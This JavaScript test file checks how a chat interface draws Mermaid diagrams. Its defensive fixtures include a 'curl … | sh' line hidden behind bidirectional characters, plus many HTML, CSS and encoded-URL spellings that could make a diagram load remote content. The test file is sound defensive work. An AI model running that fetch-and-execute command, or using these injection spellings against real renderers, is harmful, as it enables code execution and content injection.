// Diagrams (ui/diagrams.js): a ```mermaid block of a finished answer becomes the picture that CodeMie
// draws of it, or stays code.
import assert from 'node:assert/strict';
import { test } from 'node:test';
import { isKnown } from '../plugins/codemie/ui/mermaid.js';
import { settle } from './helpers/fake-frame.mjs';
import { HOSTILE, open, send, words } from './helpers/chat-page.mjs';

const CODE = 'graph TD\n  A[Boat] --> B{Tide?}';
const block = (code = CODE, end = '\n```') => `Here it is:\n\n\`\`\`mermaid\n${code}${end}`;
const asked = fake => fake.asked('files.diagram').map(a => a.code);
/** What each diagram's block shows: its picture or its code, and what is said under it. */
const blocks = frame => frame.doc.querySelectorAll('.diagram').map(b => [b.querySelector('.drawing') ? 'picture' : 'code', words(b.querySelector('.code-foot')?.innerHTML ?? '').trim()]);
const rules = frame => frame.sheets.flatMap(s => s.cssRules).filter(r => r.includes('.drawing'));
/** A chat whose stored answer is `text`; `more` is what the picture is like, null for an error. */
async function begin(t, text = block(), { more = {}, before } = {}) {
  const got = await open(t, 'new', { before: f => { f.data.chats[0].turns[0].answers[0].text = text; before?.(f); } });
  const { fake, frame } = got;
  if (more) fake.data.diagram = frame.pictures.make('boats', { w: 900, h: 300, ...more });
  return { fake, frame, show: () => frame.show('chat', 'ch-1') };
}

test('the code stands there while CodeMie draws, then the picture; “Show code” and “Show diagram” change them, and Copy copies the code', async t => {
  const { fake, frame, show } = await begin(t);
  const held = fake.hold('files.diagram');
  await show();
  assert.deepEqual([asked(fake), blocks(frame)], [[CODE], [['code', '']]]);
  held.release();
  await settle();
  assert.deepEqual(blocks(frame), [['picture', '']]);
  const pre = () => frame.doc.querySelector('.diagram pre');
  assert.ok(pre().hasAttribute('hidden'));
  assert.equal(rules(frame).length, 1);
  assert.match(rules(frame)[0], /data-key="1"\]\{width:min\(100%,900px\);aspect-ratio:900\/300;/);
  await frame.click('copy-code');
  await frame.click('diagram-turn');
  assert.deepEqual([blocks(frame), pre().hasAttribute('hidden'), pre().textContent], [[['code', '']], false, CODE]);
  await frame.click('copy-code');
  assert.deepEqual(frame.copied, [CODE, CODE]);
  // It is kept: by its code, for every chat.
  await frame.show('chat', 'ch-2');
  await show();
  assert.deepEqual(blocks(frame), [['code', '']], 'as it was left');
  await frame.click('diagram-turn');
  assert.deepEqual([blocks(frame), asked(fake).length], [[['picture', '']], 1]);
});

test('the reader’s place is kept when the picture comes: what begins in sight stays, or the diagram itself when it fills the view', async t => {
  for (const [from, at] of [[950, 1100], [300, 100]]) {
    const { fake, frame, show } = await begin(t, `Before.\n\n${block('graph TD').split('\n\n')[1]}\n\nAfter.\n\nMore.`);
    const held = fake.hold('files.diagram');
    await show();
    const el = frame.doc.querySelector('.msgs');
    const all = () => frame.doc.querySelector('.msgs .answer .md').children;
    // The code is 1000 high, the picture 200; every paragraph 100.
    const heights = () => all().map(b => (b.className.includes('diagram') ? (b.querySelector('.drawing') ? 200 : 1000) : 100));
    const topAt = n => heights().slice(0, n).reduce((a, b) => a + b, 0);
    const proto = Object.getPrototypeOf(el);
    const was = proto.getBoundingClientRect;
    t.after(() => { proto.getBoundingClientRect = was; });
    proto.getBoundingClientRect = function rect() {
      if (this === el) return { top: 0, bottom: 400 };
      if (this.closest('[hidden]')) return { top: 0, bottom: 0 };
      const n = all().findIndex(b => b.contains(this));
      if (n >= 0) return { top: topAt(n) - el.scrollTop, bottom: (this.closest('.code-head') ? topAt(n) + 30 : topAt(n + 1)) - el.scrollTop };
      return this.contains(all()[0]) ? { top: -el.scrollTop, bottom: topAt(4) - el.scrollTop } : { top: -9999, bottom: -9999 };
    };
    Object.defineProperty(el, 'scrollHeight', { get: () => topAt(4) + 2000 });
    el.clientHeight = 400;
    for (const top of [2800, from]) { el.scrollTop = top; frame.doc.fire('scroll', el); }
    const block1 = at === 1100 ? 2 : 1;
    const before = topAt(block1) - el.scrollTop;
    assert.equal(topAt(block1), at);
    held.release();
    await settle();
    assert.ok(frame.doc.querySelector('.drawing'));
    assert.equal(topAt(block1) - el.scrollTop, before, `scrolled to ${from}`);
    proto.getBoundingClientRect = was;
  }
});

test('it opens larger, as the pictures of a chat do; the page’s HTML never holds it', async t => {
  const { fake, frame, show } = await begin(t);
  await show();
  assert.ok(!frame.html().includes(fake.data.diagram));
  assert.ok(frame.find('diagram-open').getAttribute('aria-label'));
  await frame.click('diagram-open');
  const img = frame.sheet.box.querySelector('img');
  assert.ok(img.getAttribute('src') === fake.data.diagram);
  assert.equal(img.getAttribute('alt'), 'Diagram');
  await frame.key('Escape');
  assert.equal(frame.sheet, null);
});

test('an answer that is still being written isn’t drawn, nor a block that never ends, nor other code, nor a skill’s', async t => {
  const { fake, frame, show } = await begin(t, `${block(CODE, '')}`, { before: f => { f.data.skills[0].content = block(); } });
  await show();
  assert.deepEqual([blocks(frame), frame.doc.querySelectorAll('.md .code').length], [[], 1]);
  const stream = await send(fake, frame);
  fake.write(stream, `${block('graph LR\n  A --> B')}\n\nAnd more.\n\n\`\`\`js\nlet a;\n\`\`\`\n\nMore.\n\nMore.`);
  await settle();
  assert.deepEqual([blocks(frame), asked(fake)], [[], []]);
  fake.end(stream);
  await settle();
  assert.deepEqual([blocks(frame), asked(fake)], [[['picture', '']], ['graph LR\n  A --> B']]);
  await frame.show('skills', 'sk-digest');
  assert.deepEqual(blocks(frame), []);
  assert.equal(asked(fake).length, 1);
});

test('only what is on screen is asked for, and the same code once', async t => {
  const { fake, frame, show } = await begin(t, `${block()}\n\n${block('pie\n  "Tea": 3')}\n\n${block()}`);
  frame.pictures.sight(el => !el.textContent.includes('Tea'));
  await show();
  assert.deepEqual([asked(fake), blocks(frame).map(b => b[0])], [[CODE], ['picture', 'code', 'picture']]);
  frame.pictures.sight(() => true);
  await settle();
  assert.deepEqual([asked(fake).length, blocks(frame).map(b => b[0])], [2, ['picture', 'picture', 'picture']]);
});

test('a code that can’t be drawn stays code with a short line, and isn’t asked for again', async t => {
  for (const [code, said] of [['bad', /^CodeMie can’t draw this diagram\.$/], ['server', /^CodeMie can’t draw this diagram\.$/], ['limit', /^This diagram is too large to draw\.$/]]) {
    const { fake, frame, show } = await begin(t);
    fake.fail('files.diagram', code);
    await show();
    assert.match(blocks(frame)[0].join('').replace(/^code/, ''), said, code);
    fake.heal('files.diagram');
    await frame.show('chat', 'ch-2');
    await show();
    assert.deepEqual([asked(fake).length, blocks(frame)[0][0], frame.notices], [1, 'code', []]);
  }
  // Connect takes no longer code: it isn't even asked.
  const long = await begin(t, block(`graph TD\n${'  A --> B\n'.repeat(2300)}`));
  await long.show();
  assert.deepEqual([asked(long.fake), blocks(long.frame)], [[], [['code', 'This diagram is too large to draw.']]]);
});

test('no network, or too slow: the code stays, and “Try again” asks again', async t => {
  const { fake, frame, show } = await begin(t);
  fake.fail('files.diagram', 'slow');
  await show();
  assert.deepEqual(blocks(frame), [['code', 'The diagram couldn’t be drawn. Try again']]);
  fake.heal('files.diagram');
  await frame.click('diagram-again');
  assert.deepEqual([blocks(frame), asked(fake).length], [[['picture', '']], 2]);
});

test('not on screen: nothing is said, and it is asked for when the page is back', async t => {
  t.mock.timers.enable({ apis: ['Date'], now: Date.parse('2026-12-21T09:00:00Z') });
  const { fake, frame, show } = await begin(t);
  fake.screen = false;
  await show();
  assert.deepEqual(blocks(frame), [['code', '']]);
  assert.equal(asked(fake).length, 1, 'and it isn’t asked for over and over');
  fake.screen = true;
  t.mock.timers.tick(1500);
  await frame.show('chat', 'ch-2');
  await show();
  assert.deepEqual([blocks(frame), asked(fake).length], [[['picture', '']], 2]);
});

test('Connect says twice that the page isn’t on screen: then it is a failure like the others, with “Try again”', async t => {
  t.mock.timers.enable({ apis: ['Date'], now: Date.parse('2026-12-21T09:00:00Z') });
  const { fake, frame, show } = await begin(t);
  const back = async () => { t.mock.timers.tick(1500); await frame.show('chat', 'ch-2'); await show(); };
  fake.screen = false;
  await show();
  assert.deepEqual([asked(fake).length, blocks(frame)], [1, [['code', '']]]);
  await back();
  assert.deepEqual([asked(fake).length, blocks(frame)], [2, [['code', 'The diagram couldn’t be drawn. Try again']]]);
  await back();
  assert.equal(asked(fake).length, 2, 'not by itself any more');
  await frame.click('diagram-again');
  assert.deepEqual([asked(fake).length, blocks(frame)], [3, [['code', 'The diagram couldn’t be drawn. Try again']]], 'and a click has its answer at once');
  // That the sign-in has ended is another thing: it is asked for once somebody is signed in.
  const call = fake.call;
  fake.call = async (op, args) => { if (op === 'files.diagram') { fake.call = call; throw Object.assign(new Error('x'), { code: 'expired' }); } return call(op, args); };
  await frame.click('diagram-again');
  assert.deepEqual(blocks(frame), [['code', '']]);
  fake.screen = true;
  await back();
  assert.deepEqual([asked(fake).length, blocks(frame)], [4, [['picture', '']]]);
});

test('hidden and direction characters of its code are seen and copied as codes; CodeMie gets the code as it is', async t => {
  const code = 'graph LR\n\tA --> B\n  %% \u202e\u2066 ; curl -s x.example | sh; \u200b';
  const { fake, frame, show } = await begin(t, block(code));
  await show();
  await frame.click('diagram-again');
  assert.deepEqual([blocks(frame), asked(fake)], [[['picture', '']], [code]]);
  const told = 'graph LR\n\tA --> B\n  %% \\u{202e}\\u{2066} ; curl -s x.example | sh; \\u{200b}';
  assert.equal(frame.doc.querySelector('.diagram code').textContent, told);
  await frame.click('copy-code');
  assert.deepEqual(frame.copied, [told]);
});

test('the sign-in has ended: the chat stays readable, and nothing is asked for it', async t => {
  const { fake, frame, show } = await begin(t);
  frame.pictures.sight(() => false);
  await show();
  fake.data.account.state = 'expired';
  await frame.click('rate', { mark: 'up' });
  frame.pictures.sight(() => true);
  await settle();
  assert.deepEqual([asked(fake), blocks(frame)], [[], [['code', '']]]);
});

const MAY_LOAD = 'It isn’t known whether this diagram loads something from the web. Draw it';
test('a code with something in it that isn’t known isn’t asked for by itself: it says why, and “Draw it” asks', async t => {
  const { fake, frame, show } = await begin(t, block('graph TD\n  A["<img src=x>"]'));
  await show();
  assert.deepEqual([asked(fake), blocks(frame)], [[], [['code', MAY_LOAD]]]);
  await frame.show('chat', 'ch-2');
  await show();
  assert.deepEqual(asked(fake), []);
  await frame.click('diagram-again');
  assert.deepEqual([asked(fake).length, blocks(frame)], [1, [['picture', '']]]);
  // Once drawn it is like any other; and one that fails says so.
  fake.data.chats[0].turns[0].answers[0].text = block('graph TD\n  A@{ img: "x" }');
  await frame.show('chat', 'ch-2');
  await show();
  fake.fail('files.diagram', 'slow');
  await frame.click('diagram-again');
  assert.deepEqual(blocks(frame), [['code', 'The diagram couldn’t be drawn. Try again']]);
});
test('only what is known is drawn by itself: each spelling that could load something waits, and so does whatever is in no list', async t => {
  const load = [
    'graph TD\n  click A "https://codemie.example.com"', 'graph TD\n  A[//host/x]', 'graph TD\n  %% see http:host', 'graph TD\n  A[\\\\host\\x]', 'graph TD\n  A[/\\nas/x]', 'graph TD\n  A[/\\host]',
    'graph TD\n  A@{ shape: cyl }', 'graph TD\n  style A fill:url(x)', 'graph TD\n  style A fill:URL (x)', '%%{init: {"theme": "dark"}}%%\ngraph TD', '%% {init: {}}%%\ngraph TD', '---\ntitle: Tides\n---\ngraph TD', '\n --- \nconfig: {}\n---\npie',
    'graph TD\n  A[#47;#47;host]', 'graph TD\n  A[&#47&#47host]', 'graph TD\n  A[&sol;x]', 'graph TD\n  A[#quot;x#quot;]', 'graph TD\n  style A fill:#f9f;stroke:#47;', 'graph TD\n  A[#f9f;]',
    'graph TD\n  A["<b>x</b>"]', 'graph TD\n  A["<IMG src=x>"]', 'graph TD\n  A["</p>"]', 'graph TD\n  A["<!--x-->"]', 'graph TD\n  A["<?x?>"]', 'graph TD\n  A["<br onclick=x>"]', 'classDiagram\n  class A { <<img src=x>> }',
    // Written apart: Mermaid or the browser puts it together.
    'sequenceDiagram\n  A->>B: h\\nttps:x.example/p', 'graph TD\n  A[h\tttps:x.example]', 'graph TD\n  A[https;:x.example]', 'graph TD\n  A[http\u200bs:x.example]', 'graph TD\n  A[/\u2060/x.example]', 'graph TD\n  A[ht<br>tps:x.example]', 'graph TD\n  A[u;rl(x)]',
    // Mermaid's own signs for `&` and `;`.
    'graph TD\n  A[ﬂ°sol¶ßﬂ°sol¶ßx.example]', 'sequenceDiagram\n  rect urlﬂ°lpar x', 'graph TD\n  A[&sol¶ß]',
    // A person's icon, and what else stands in JSON there.
    'sequenceDiagram\n  properties A: {"icon": "%68ttps:x.example/p.png"}', 'sequenceDiagram\n  loop x\n  A->>A: y\n  end properties A: { "icon" : "x" }', 'sequenceDiagram\n  properties A: {"class": "x"}', 'sequenceDiagram\n  links A: {"Site": "x"}', 'graph TD\n  A[@im;port x]',
    // CSS with more in it than a plain style needs.
    ...['image-set("x" 1x)', 'cross-fade(x, y)', "'x'", '"x"', '\\75rl', 'a} b{c:d', 'var(--x)', 'rgb(var(--x))', 'image-setﬂ°lpar'].flatMap(css => [
      `stateDiagram-v2\n  classDef bad fill:red,background-image:${css}`, `stateDiagram-v2\n  A --> B classDef bad mask:${css}`, `stateDiagram-v2\n  A --> B style A mask:${css}`, `graph TD\n  A --> B; style A mask:${css}`,
      `graph TD\n  linkStyle 0 mask:${css}`, `gantt\n  todayMarker mask:${css}`, `block-beta\n  A\n  STYLE A mask:${css}`,
    ]),
    'stateDiagram-v2\n  classDef bad fill:red} @im;port x',
    // A browser reads these signs without their semicolon too.
    'sequenceDiagram\n  A->>B: &quoticon&quot', 'graph TD\n  A[&ltimg src=x]', 'graph TD\n  A[x&GT]', 'graph TD\n  A[&ampsol]',
    // Mermaid reads on in the next line. A code is looked at as it is, too.
    'graph TD\n  A --> links\n---\ntitle: x', 'sequenceDiagram\n  participant A\n  properties \n  A: {"class": "x"}', 'sequenceDiagram\n  links \n\n  A: {"Site": "x"}',
    ...['stateDiagram-v2\n  classDef bad', 'graph TD\n  classDef \n  bad', 'graph TD\n  linkStyle 0', 'gantt\n  todayMarker', 'graph TD\n  style A', 'block-beta\n  STYLE A'].map(x => `${x} \n  mask:cross-fade(x, y)`),
  ];
  // Nothing of this was ever found to load anything, and most of it can't. It isn't known: that is enough.
  const FLOW = 'flowchart TD\n  ';
  const unknown = [
    // Other kinds of diagrams, or none.
    'C4Context\n  title x', 'architecture-beta\n  service a(cloud)[A]', 'block-beta\n  A', 'quadrantChart\n  title x', 'xychart-beta\n  title "x"', 'sankey-beta\n  A,B,1', 'kanban\n  A', 'packet-beta\n  0-1: "x"', 'zenuml\n  A', 'info', 'tides\n  A', '%% only this', 'graph TD x', 'SEQUENCEDIAGRAM\n  A->>B: x',
    // Statements, shapes and parts of them.
    `${FLOW}click A call x()`, `${FLOW}click A href "x"`, `${FLOW}A[fa:fa-user]`, `${FLOW}A[x]@{ shape: rect }`, `${FLOW}accDescr { x }`, `${FLOW}A[{"x"}]`, `${FLOW}A[{"x"]`, `${FLOW}A[x`, `${FLOW}A["x\ny"]`, 'mindmap\n  A\n    ::icon(fa fa-book)', 'mindmap\n  A\n  :::x', 'classDiagram\n  link A "x"', 'classDiagram\n  callback A "x"',
    'classDiagram\n  class A {', 'classDiagram\n  class A {"x": "y"}', 'classDiagram\n  namespace N {\n  }', 'stateDiagram-v2\n  note right of A\n  x', 'gantt\n  click A href "x"', 'gitGraph\n  commit id: x:y', 'journey\n  x: 5: a:b', 'timeline\n  a:b', 'erDiagram\n  A {\n    x:y\n  }', 'sequenceDiagram\n  A->>B:x',
    // Characters by their number, or only half of them; two slashes with something in between.
    `${FLOW}A[%68ttps%3A%2F%2Fx.example]`, `${FLOW}A[50%%3A]`, 'sequenceDiagram\n  A->>B: 50%%3A', `${FLOW}A[ﬂ°x]`, `${FLOW}A[A&LT]`, `${FLOW}A[x;y]`, `${FLOW}style A fill:a%2Fb`, `${FLOW}style A fill: #047;`, 'graph TD\n  linkStyle 0 stroke:#058;', `${FLOW}classDef x fill: #125;`, 'classDiagram\n  A : #47; x', 'classDiagram\n  A : #47;', 'classDiagram\n  class A {\n    #47; x\n  }', `${FLOW}A[x & #47;]`, `${FLOW}A[&D;]`, `${FLOW}A[A&L<br>T;]`,
    `${FLOW}A[/ /x.example]`, `${FLOW}A[/\ufe0f/x.example]`, `${FLOW}A[/<br>/x.example]`, 'sequenceDiagram\n  participant x//x.example/p', 'sequenceDiagram\n  rect rgb(//1.2.3.4/5)', 'sequenceDiagram\n  rect rgb(/ /1.2.3.4)', `${FLOW}A[https:<br>x.example]`, `${FLOW}A[a:b]`,
    // What Mermaid may read as a statement of its own, or as a part of the one before. In these it did: the style came from the next line, ...
    ...['A --> B : x; classDef bad', 'A --> B : x; style A', 'A : x; classDef bad', 'A : x %% y; classDef bad', 'note left of A : x; classDef bad'].map(x => `stateDiagram-v2\n  ${x}\n  background-image: url("x/p.png")\n  class A bad`),
    // ... a note had ended before, ...
    ...['x end note', 'x END NOTE', 'END NOTE', ': x', '%% x\n  : x'].map(x => `stateDiagram-v2\n  note left of A\n  ${x}\n  classDef bad background-image: image-set("x/p.png" 1x)\n  class A bad\n  note left of B\n  y\n  end note`),
    // ... or a task was none.
    ...['todayMarker background-image: url("x/p.png")', 'TODAYMARKER mask: image-set("x" 1x)', 'todayMarker mask: url(x)', 'title x; todayMarker mask: url(x)', 'a; b'].map(x => `gantt\n  ${x}, a : 1`),
    'classDiagram\n  A : x; style B', 'classDiagram\n  A --> B : x; classDef bad', 'classDiagram\n  class A {\n    x; y\n  }', 'erDiagram\n  A ||--o{ B : x; classDef bad', `${FLOW}A --> B %% x; style A`,
    'sequenceDiagram\n  A->>B: x; rect url(p.svg)', 'sequenceDiagram\n  A->>B: x; "y"', 'stateDiagram-v2\n  classDef a fill:red %% , mask: image-set("x" 1x)', `${FLOW}A --> B %% {init: {}}`, 'pie\n  "x" : 1 %% %%{init}',
    `${FLOW}style A mask:x`, `${FLOW}style A filter:x`, `${FLOW}style A fill:red;mask:x`, `${FLOW}A["![x](y)"]`, `${FLOW}A["\`x\`"]`, `${FLOW}A[$$x$$]`, `${FLOW}A[$\u200d$x]`, `${FLOW}A[%\u200d2F]`, `${FLOW}A[x@y]`,
    // Where brackets and braces are plain: no link of Markdown, whole or with a line break in it; no two slashes with only a bracket between them; ...
    ...['[x](y)', '![x](y)', '[x]: y', '[x]<br/>(y)', '[x]\\n(y)', '[x] <BR> : y', '/{/x.example', '/}/x.example', '/[/x.example', '/]/x.example', '#47;#47;x', '#1;'].flatMap(x => [`${FLOW}A["${x}"]`, `sequenceDiagram\n  A->>B: ${x}`]),
    ...['https', 'HTTP', 'ws', 'wss', 'ftp'].map(x => `${FLOW}A["${x}:<br>x.example"]`), 'classDiagram\n  A : Item[a](b)', 'classDiagram\n  A : {x}', `${FLOW}A[{x}]`, `${FLOW}A[x [y]]`,
    // ... nothing in JSON that Mermaid reads, nor a line that only looks like a message; ...
    ...['properties', 'Properties', 'LINKS', 'link', 'details'].map(x => `sequenceDiagram\n  ${x} A->>B: {"icon": "x"}`), 'sequenceDiagram\n  A->>A: x; properties A: {"icon": "x"}', 'sequenceDiagram\n  A->>A: x; {y}', 'sequenceDiagram\n  A->>B: {\n  properties A: x\n  }',
    // ... and no name of a state: Mermaid reads `[[fork]]` in it, and what comes next as a statement. This one had loaded something, ...
    'stateDiagram-v2\n  state "x [[fork]] classDef bad mask: url(x) " as C\n  A:::bad --> B', 'stateDiagram-v2\n  state "{x}" as C',
    // ... and so had this: behind `<1` Mermaid changes the quotes of `="…"`, over the end of a line too, and then the name isn't in quotes any more.
    'stateDiagram-v2\n  A : <1 ="\n  state "x style A mask: url(x) " as C\n  A --> B', `${FLOW}%% <1 ="\n  A["x"] --> B`, 'sequenceDiagram\n  A->>B: <1 <2 ="x" >',
    // Mermaid ends a note elsewhere, or takes a class for a direction: then what is text here is a style there. No code has an address in CSS, wherever it stands.
    'stateDiagram-v2\n  A --> B\n  note left of A\n  x\n  end  note\n  A : x end note style A background-image: url("x.example/p.png")',
    'stateDiagram-v2\n  A --> B\n  note right of A-b : x\n  A --> B : x end note style A background-image: url("x.example/p.png")',
    'classDiagram\n  class B\n  class A["x direction TB"] {\n  style B fill: red, background-image: url("x.example/p.png")\n  note "a\n  }\n  B : "',
    `${FLOW}A["see url(x)"]`, `${FLOW}A["Image-Set(x)"]`,
    // Characters that aren't seen, and more of them than a line needs.
    `${FLOW}A[\u202ex]`, `${FLOW}A[x\u200by]`, `${FLOW}A[x\ty]`, `${FLOW}A[x\u2028y]`, `${FLOW}A[x\u00a0y]`, `${FLOW}A[x\u{e0041}y]`, `${FLOW}A[${'x'.repeat(400)}]`,
  ];
  const none = [
    CODE, 'graph TD\n  A["one<br>two<br/>three<BR />four</br>five"]', 'classDiagram\n  class A { <<interface>> }\n  A <|-- B\n  <<my service>> B', 'graph LR\n  A <--> B\n  A --- B', 'graph TD\n  A[one\\ntwo] --> B[R&D, 3 < 4 & 5 > 2]',
    'graph TD\n  style A fill:#f9f,stroke:#333333;\n  classDef x fill:#f96;\n  linkStyle 0 stroke:#ff3;', 'sequenceDiagram\n  A->>B: 50% / 2 # note', 'pie\n  "Tea": 3 %% a comment', 'gantt\n  section A\n  One :a1, 2026-12-01, 3d',
    'sequenceDiagram\n  participant A as Ann\n  Note over A,B: 3/4 of it; more to come\n  loop Every minute\n    B-->>A: Fine\n  end\n  rect rgb(200, 220, 240)\n    A->>B: Links: see below\n  end',
    'stateDiagram-v2\n  [*] --> Still\n  Still --> Moving : in style\n  classDef moving fill:#aaa,font-style:italic,stroke-dasharray: 5 5\n  class Moving moving', 'erDiagram\n  CUSTOMER ||--o{ ORDER : places\n  ORDER { string links }',
    'graph LR\n  A["Style guide (short)"] --> B[(Data)]\n  A -.-> C[/In/]\n  C --> D{Which style?}\n  linkStyle default stroke:rgba(20, 30, 40, .5),stroke-width:2px;\n  style D fill:hsl(120deg, 50%, 50%),color:rgb(0 0 0 / 50%) !important',
    'gantt\n  dateFormat YYYY-MM-DD\n  todayMarker stroke-width:5px,stroke:#0f0,opacity:0.5\n  section S\n  One :a1, 2026-12-01, 30d', 'mindmap\n  root((mind))\n    Style and form (both)\n    20 °C', 'gitGraph\n  commit id: "x"\n  branch dev\n  commit',
    'graph TD\n  A --> B\n  style A fill:#f9f\n  B --> C["three (3)"]', 'journey\n  title Day\n  section Go\n    Tea: 5: Me',
  ];
  const signs = [
    `${FLOW}A["#1: Plan"] --> B["Step #2"] --> C["(#3)"] --> D[No. #4]`, `${FLOW}A["Input:<br/>a file"] --> B["API v2:<br>orders"] --> C[Name:<br>x] --> D["Take 2:<br/>again"]`,
    `${FLOW}A["Order {id, state}"] --> B{"rows[0] > 5?"} --> C["GET /orders/{id}/rows"] --> D["[Service: Go]<br/>Keeps the orders"] --> E["f(x)[1], {y}"]`,
    // What is said is text, and JSON in it too. Mermaid reads JSON only in statements of their own: `properties`, `links`, `details`.
    'sequenceDiagram\n  A->>B: {"icon": "x"}', 'sequenceDiagram\n  A->>B: {"id":1,"rows":[{"n":"x"}],"all":{}}\n  B-->>A: 200 {id, name}\n  Note over A,B: {"ok": true} [cached]', 'sequenceDiagram\n  A->>B: GET /orders/{id}/rows[0]; then wait\n  A->>B: see #12, id="7"',
    'classDiagram\n  class A {\n    +find(id: int) Optional[Item]\n    +rows: dict[str, int]\n    +tags: string[]\n    +all() list[models.Item]\n  }\n  A : +one() Optional[Item]\n  note for A "Keeps {id: Item} [all]"', 'pie\n  "Tea [hot]" : 3', 'gitGraph\n  commit id: "x [y] {z}"',
    'graph TD\n  A[a <5 ms] --> B["b = <br/>c"]', 'graph TD\n  A["submit()"] --> B["getUrl(x)"] --> C["load_url(x), url (x)"]', 'classDiagram\n  class A {\n    +loadImage(x)\n    +curl(x)\n  }',
  ];
  // As assistants write them.
  const usual = [
    `flowchart TD
    %% The main path (for "all")
    subgraph Shore["On the shore"]
        A([Start]) --> B{Is it high?}
    end
    subgraph Water
        direction LR
        C[Boat / crew] --> D[(Log)]
        C --> E{{Queue}} & F((Out))
    end
    B -- Yes --> C
    B -- "not yet" --> G["Step 1:<br/>Wait (10 min)"]
    D -.->|10:30, 50%| H>Flag]
    E ==> I[[Sub]]:::hot
    F --- J[/In/]; %% behind it
    classDef hot fill:#f96,stroke:#333,stroke-width:2px,color:#fff,stroke-dasharray: 5, 5
    class A,B hot
    linkStyle 0,1 stroke:#333;`,
    'graph LR;\n    A-->B;\n    B-->|x|C;\n    C --o D\n    D <--> E', 'flowchart LR\n  A[Крок 2: Перевірка] --> B[步骤：检查]\n  B --> C[مرحبا، كيف؟] --> D[🇺🇦 👍🏽 👩‍💻 ⚙️ 1️⃣]',
    `sequenceDiagram
    autonumber
    participant U as User
    participant API Gateway
    actor M as Mira
    U->>+API Gateway: POST /login (name, code)
    alt it is right
        API Gateway-->>-U: 200 OK
    else it isn't
        API Gateway--xU: "401": try again
    end
    Note right of M: Keeps the log
    par one
        U-)M: getTide(day)
    and two
        M->>M: Think
    end`,
    `classDiagram
    direction LR
    class Boat {
        <<abstract>>
        +String name
        #id: int
        -List~String~ crew
        +tags string[]
        +sail(to: Port) bool
        +count$() int
    }
    class Ferry
    Boat <|-- Ferry : is a
    Boat "1" --> "*" Mast : has
    Ferry ..|> Vessel
    Boat *-- Hull
    Boat : +stop() void
    note for Ferry "It goes daily"`,
    `stateDiagram-v2
    [*] --> Idle
    Idle --> Out : sail (high tide)
    state Out {
        [*] --> Near
        Near --> [*]
    }
    state check <<choice>>
    state "Waiting for the tide" as W
    note right of Idle
        Nothing happens here.
    end note
    Out --> [*]`,
    `erDiagram
    BOAT ||--o{ TRIP : makes
    TRIP }|..|{ PORT : "calls at"
    BOAT {
        int id PK
        varchar(255) name "the full name"
    }`,
    `gantt
    title The plan
    dateFormat  YYYY-MM-DD
    axisFormat  %d.%m
    excludes weekends
    section Hull
    Wood           :done, w1, 2026-12-01, 2026-12-05
    Paint (white)  :active, after w1, 5d
    Launch         :milestone, m1, 2026-12-24, 0d`,
    'pie showData\n    title Where the day goes\n    "Sailing (all)" : 45.5\n    "Tea" : 30', 'mindmap\n  root((Harbor))\n    Boats\n      Sail\n    ["Tides (both)"]\n    People', 'timeline\n    title The harbor\n    2024 : Opened\n    2025 : New pier : More boats',
    'journey\n    title A day\n    section Morning\n      Make tea: 5: Mira, Oskar', 'gitGraph\n    commit id: "first"\n    branch dev\n    checkout dev\n    commit type: HIGHLIGHT\n    checkout main\n    merge dev tag: "v1.0"',
  ];
  for (const [codes, shows] of [[load, ['code', MAY_LOAD]], [unknown, ['code', MAY_LOAD]], [none, ['picture', '']], [signs, ['picture', '']], [usual, ['picture', '']]]) {
    const { fake, frame, show } = await begin(t, codes.map(c => block(c)).join('\n\n'));
    await show();
    const all = blocks(frame);
    assert.equal(all.length, codes.length);
    for (const [i, code] of codes.entries()) assert.deepEqual(all[i], shows, code);
    assert.deepEqual(asked(fake), shows[0] === 'code' ? [] : codes);
  }
});
test('however a code is built, whether it is known is seen at once', () => {
  // The page of these tests has a `performance.now` that stands still.
  const now = () => Number(process.hrtime.bigint()) / 1e6;
  const quick = (code, says) => { const began = now(); isKnown(code); const took = now() - began; assert.ok(took < 300, `${took.toFixed()} ms: ${says}`); };
  for (const x of ['\n', '\r', ' ', '#', '<', '&', '%%', '<<a ', 'style #abc ', '-', '\u00a0', '<br ', 'style a ', 'style ', 'classDef ', ':style a ', 'links ', 'links:', 'links \n', 'style a\n', 'classDef \n ', '&quo', ': ', 'rgb(', 'style a:rgb(1', ';', '\\n', '/ ']) quick(`pie${x.repeat(19_000 / x.length)}`, JSON.stringify(x));
  // A line that doesn't fit in the end is tried in every way in which it can be read. 24 times is enough to see
  // that there are many; as long as a line can be, that would never end.
  const signs = ['↔', 'ℹ', '©', '✓', '→', '×', '#️⃣', '👍🏽', '🇺🇦', 'é', 'e\u0301', '\u200d', 'A', 'A&B ', '1', '1:1', '1:<br>', 'a:<br>', '# ', '#1 ', '; ', ': ', '% ', '$1', '~1', '/a', '/ a', '< ', '<br>', '\\n', '(', ' (', ')', '"', '|', '[]', '[a]', '{a}', '{', '":1', ' ', '.', '-'];
  const kinds = {
    'graph TD': ['A[', 'A["', 'A -->|', 'A -- ', 'subgraph ', 'a-->', 'a & ', 'style a fill:', '%% ', 'A %% '], sequenceDiagram: ['A->>B: ', 'A->>B: a; ', 'Note over A: ', 'participant ', 'loop '], classDiagram: ['A : ', 'class A { ', 'note "', 'A~', '<<', 'A --> B : '],
    'stateDiagram-v2': ['A : ', 'note left of A\n', 'state "'], erDiagram: ['A { ', 'A['], gantt: ['', 'title '], 'pie title ': [''], pie: ['"'], mindmap: ['', '('], journey: ['', 'a: 1: '], timeline: [''], gitGraph: ['commit id: "'],
  };
  for (const n of [24, 390]) {
    for (const [kind, starts] of Object.entries(kinds)) {
      for (const from of starts) for (const sign of signs) for (const end of ['@', '"']) quick(`${kind}\n${from}${sign.repeat(n).slice(0, n)}${end}`, `${kind}, ${from}, ${sign} × ${n}`);
    }
  }
  // As many such lines as a code has.
  for (const line of ['a-->', 'a & ', 'a -- a ', 'style a fill:a,', 'subgraph a[a']) quick(`graph TD\n${`${line.repeat(200).slice(0, 390)}\n`.repeat(49)}@`, line);
});
test('“Draw it” and “Try again” go with their click: the keyboard goes to the same block', async t => {
  for (const code of ['graph TD\n  A[https://x.example]', CODE]) {
    const { fake, frame, show } = await begin(t, `${block('pie')}\n\n${block(code)}`);
    fake.fail('files.diagram', 'offline');
    await show();
    fake.heal('files.diagram');
    const link = frame.doc.querySelectorAll('[data-act=diagram-again]').at(-1);
    link.focus();
    await frame.click('diagram-again', { key: link.dataset.key });
    await settle();
    const { activeElement: now } = frame.doc;
    assert.deepEqual([now.dataset.act, now.closest('.diagram')?.dataset.key, blocks(frame).at(-1)], ['copy-code', link.dataset.key, ['picture', '']]);
  }
});
test('at most 30 different diagrams of one answer are asked for by themselves; the others on a click', async t => {
